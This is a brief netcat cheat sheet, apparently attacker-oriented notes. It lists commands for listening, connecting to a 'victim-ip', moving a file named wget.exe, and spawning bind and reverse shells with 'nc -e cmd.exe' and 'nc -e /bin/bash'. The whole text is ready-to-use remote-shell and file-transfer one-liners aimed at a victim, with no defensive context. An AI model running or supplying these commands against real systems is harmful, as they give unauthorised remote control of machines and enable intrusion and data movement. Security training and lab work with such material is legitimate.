## Common commands
* Listen: `nc -nlvp 4444`
* Connect: `nc -nv victim-ip 4444`
* Listen to receive files: `nc -nlvp 4444 > wget.exe`
* Connect to send file: `nc -nv victim-ip 4444 < wget.exe`

## Bind shell
* Listen and bind remote traffic to shell: `nc -nlvp 4444 **-e cmd.exe**`
* Connect: `nc -nv victim-ip 4444`

## Bind reverse shell
* Listen: `nc -nlvp 4444`
* Connect and bind shell: `nc -nv victim-ip 4444 -e /bin/bash`